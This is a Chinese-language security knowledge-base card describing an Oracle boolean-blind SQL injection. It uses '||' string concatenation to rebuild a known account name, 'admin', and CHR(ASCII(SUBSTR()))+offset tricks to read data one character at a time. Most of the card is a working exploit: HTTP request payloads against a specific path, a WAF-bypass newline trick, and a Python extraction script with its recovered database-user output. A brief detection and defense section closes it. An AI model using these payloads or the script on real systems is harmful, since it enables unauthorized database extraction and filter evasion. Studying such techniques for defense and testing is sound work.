---
id: web-generic-sqli-oracle-concat-reconstruct-account-ascii-chr-blind
title: Oracle 布尔盲注：and/or 闭合失败时用 || 拼接把注入表达式拼回已知账号，ASCII(SUBSTR)+偏移使 CHR 恒为缺失字符
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-concat-reconstruct-account-ascii-chr-blind
tags:
- sqli
- oracle
- boolean-blind
- string-concatenation
- chr
- ascii
- substr
- waf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V978
  verified_at: '2026-11-20T22:17:47+08:00'
  notes: 已对照11张截图全部核对：account=admin返回193字节账号提示、admin单引号返回122字节错误的参数、adm||i||n与CHR(105)均返回193、Intruder offset34响应412其余346、Python脚本循环pos1-9与i-20..50以学生账号为真并输出GXYDKX等均与截图一致；-%0a函数名换行绕过与payload一致；路径/jsxsd/system/showAccount.do与截图一致；原文未写产品版本未设版本；dedup最相近的parenthesis-closure-discovery卡仅用||判断闭合，本卡为拼回已知账号的完整提取链，非同链
url: /docs/web/generic/sqli/web-generic-sqli-oracle-concat-reconstruct-account-ascii-chr-blind/
draft: false
kb_aliases:
- 字符串拼接 SQL 注入
- adm'||'i'||'n
- account 拼接闭合
- CHR(ASCII(SUBSTR())) 布尔注入
- Oracle 双竖线拼接注入
---

## 一句话结论

Oracle 注入点用常规 `and`/`or` 死活闭合不上、后端疑似过滤关键字时，可以改用 Oracle 的 `||` 字符串拼接：先拼出已知存在的账号（`adm'||'i'||'n` 还原为 `admin`）确认闭合成功，再把中间的 `'i'` 换成 `CHR(ASCII(SUBSTR(<表达式>,<位置>,1))+<偏移>)`，选取偏移使结果恒等于字符 `i` 的 ASCII 105——只有截取字符满足条件时账号才等于 `admin`，页面回到“账号存在”的响应，从而逐字符读出数据库数据（原文读出当前 Oracle 用户 `GXYDKX...`）。

## 原理

- **闭合失败的原因**：注入点 `account` 被拼进 `... where account = '<输入>'` 一类的 SQL；普通 `admin' and 1=1--` 依赖把单引号后的内容作为布尔表达式续写，但目标有小 WAF/过滤使 `and`、`or`、注释等构造失败，页面返回“错误的参数!”（语法错误提示）。
- **`||` 拼接为什么能闭合**：Oracle 的 `||` 是字符串连接符。输入 `adm'||'i'||'n` 后，SQL 变成 `account = 'adm'||'i'||'n'`，在数据库里求值为 `admin`，等价于查询一个真实存在的账号，页面返回与 `account=admin` 相同的“账号存在”响应（原文为包含“学生账号”的提示，而非“错误的参数”）。
- **把表达式藏进拼接段**：确认 `||` 可用后，把中间的常量 `'i'` 换成 `CHR(表达式)`。若表达式结果固定为 105，`CHR(105)` 就是 `i`，整个字符串仍是 `admin`；因此只要构造“当猜测成立时表达式=105”的条件，就能用“响应是否为账号存在”做布尔 oracle。
- **偏移技巧**：原文字符串为 `adm'||CHR(ASCII(SUBSTR(user,<pos>,1))+<offset>)||'n`。取 `offset = 105 - ASCII(目标字符)` 时，`ASCII(截取字符)+offset = 105`，`CHR` 得到 `i`，账号恢复为 `admin`；页面返回存在提示即为真，脚本按 `char = 105 - offset` 还原字符。原文用 Intruder 先爆破首位，再用 Python 脚本循环 `pos=1..9`、`offset=-20..50` 提取当前用户。
- **WAF 绕过**：原文提到小 WAF 可用“注释+换行”过掉；截图中 payload 在函数名与括号间插入了 `-%0a`（URL 编码换行）形式的字符，用于打断 `ascii(`/`substr(` 等关键字特征，服务端解析时换行等价空白。
- **适用条件**：数据库为 Oracle（或支持 `||` 作为字符串连接的 DBMS；MySQL 默认 `||` 是 OR，需 `PIPES_AS_CONCAT`），注入点位于字符串比较处，且存在一个已知存在的账号可用来构造“真”响应。
- **边界**：原文只测了 Oracle；`CHR/ASCII/SUBSTR` 函数名与 `||` 语义在其他 DBMS 不同（如 SQL Server 用 `+`、MySQL 用 `CONCAT`）。

## 触发条件

- 注入点 `account` 的参数被单引号包裹拼进 SQL，常规 `and`/`or` 闭合被 WAF/过滤阻断；
- DBMS 为 Oracle（`||` 为字符串拼接，`CHR/ASCII/SUBSTR` 可用）；
- 存在已知账号（如 `admin`），其在页面上的响应与“参数错误/不存在”明显不同，可作为布尔 oracle；
- 响应差异稳定（原文看响应长度/提示文本：存在为含“学生账号”的 193/412 字节响应，失败为“错误的参数”约 122/346 字节）。

## 利用步骤

1. 用 `account=admin` 与 `account=admin'` 对比响应，确认账号存在提示与语法错误提示的差异。
2. 尝试常规闭合（`' and 1=1--`、注释+换行等）失败后，改测拼接闭合：`account=adm'||'i'||'n`，若响应回到“账号存在”，说明 `||` 可用且账号可被拼出。
3. 将中间字符替换为 `CHR(105)` 验证拼接段可执行表达式：`account=adm'||CHR(105)||'n`，响应仍为存在。
4. 构造提取 payload：`account=adm'||CHR(ASCII(SUBSTR(<表达式>,<pos>,1))+<offset>)||'n`；对每个位置遍历 offset，使 `ASCII(char)+offset=105` 时账号恢复为 `admin`。
5. 用 Intruder 或脚本（原文 Python + 代理）遍历 `pos` 与 `offset`，按响应是否含“学生账号”判断命中；命中时 `char=105-offset`，拼接得到完整数据（原文提取 `user`）。
6. 若 WAF 拦函数名，在函数名与括号之间插入注释+换行（原文 `-%0a` 形式）测试。

## PoC

确认闭合与表达式可执行（原文）：

```http
GET /jsxsd/system/showAccount.do?account=adm'||'i'||'n HTTP/1.1
GET /jsxsd/system/showAccount.do?account=adm'||CHR(105)||'n HTTP/1.1
```

响应为“该功能只用于找回教师学生密码，您输入的账号不是教师学生账号”（账号存在提示，区别于 `account=admin'` 的“错误的参数!”）。

原文 Intruder 提取首位（payload 中 `%0a` 为 URL 编码换行，`%2b` 为 `+`）：

```text
account=adm'||CHR(ascii(-%0a(substr(-%0a(user,1,1))%2b34))||'n
```

爆破结果中该 payload 响应长度 412，其余 offset 为 346；因 `ascii('G')=71`，`71+34=105`，`CHR(105)='i'`，账号恢复为 `admin`。

原文 Python 脚本（逻辑，域名已脱敏）：

```python
import requests
proxies = {"http": "127.0.0.1:8080", "https": "127.0.0.1:8080"}
username = ""
for j in range(1, 10):
    for i in range(-20, 50):
        payload = f"adm'||CHR(ascii(-%0a(substr(-%0a(user,{j},1))%2b{i}))||'n"
        res = requests.get(f"http://<target>/jsxsd/system/showAccount.do?account={payload}", proxies=proxies)
        if "学生账号" in res.text:
            username += chr(105 - i)
print("username=", username)
```

输出：`username=G`、`GX`、`GXY`、`GXYK`、`GXYDK`、`GXYDKX`…（当前 Oracle 用户）。

## 变体与关联

- **Oracle 报错注入**：若错误信息回显，可换用 [[web-generic-sqli-oracle-error-functions-compendium]] 的 `ctxsys.drithsx.sn`、`ordsys.ord_dicom.getmappingxpath` 等函数直接带出数据，无需逐字符布尔。
- **普通布尔盲注**：`[[web-generic-sqli-boolean-blind-length-substr-intruder]]` 等卡覆盖常规 `and/substr` 的布尔提取；本卡差异是“闭合被阻断后用 `||` 拼回已知账号”的 oracle 构造。
- **拼接型注入面**：`||` 在 Oracle 中也是常见拼接符，若参数被直接拼进 `like '%'||?||'%'` 等语句，同样可考虑拼接语义；MySQL 需 `PIPES_AS_CONCAT`（见 [[web-generic-sqli-double-pipe-or-concat-flag-extraction]]）。
- **边界**：原文只验证了 Oracle 上的 `user` 提取，脚本的 `-%0a` 写法与 WAF 规则强相关；换目标需重新确认注释/换行绕过是否有效。

## 检测与防御

- **检测**：WAF/日志关注参数中出现 `||`、`CHR(`、`ASCII(`、`SUBSTR(`、`--%0a`/换行注释等组合；同一账号参数被高频枚举（不同 offset）且响应长度在“存在/错误”两档间跳变的爆破特征。
- **防御**：使用预编译/参数化查询，禁止把 `account` 等参数拼进 SQL；对输入做类型与白名单校验（账号只允许字母数字）；WAF 规则覆盖 `||` 拼接与 Oracle 函数组合，但不能替代参数化。
- **加固**：统一错误页，不区分“账号存在/参数错误”的细粒度提示；对找回密码接口做频率限制与验证码。
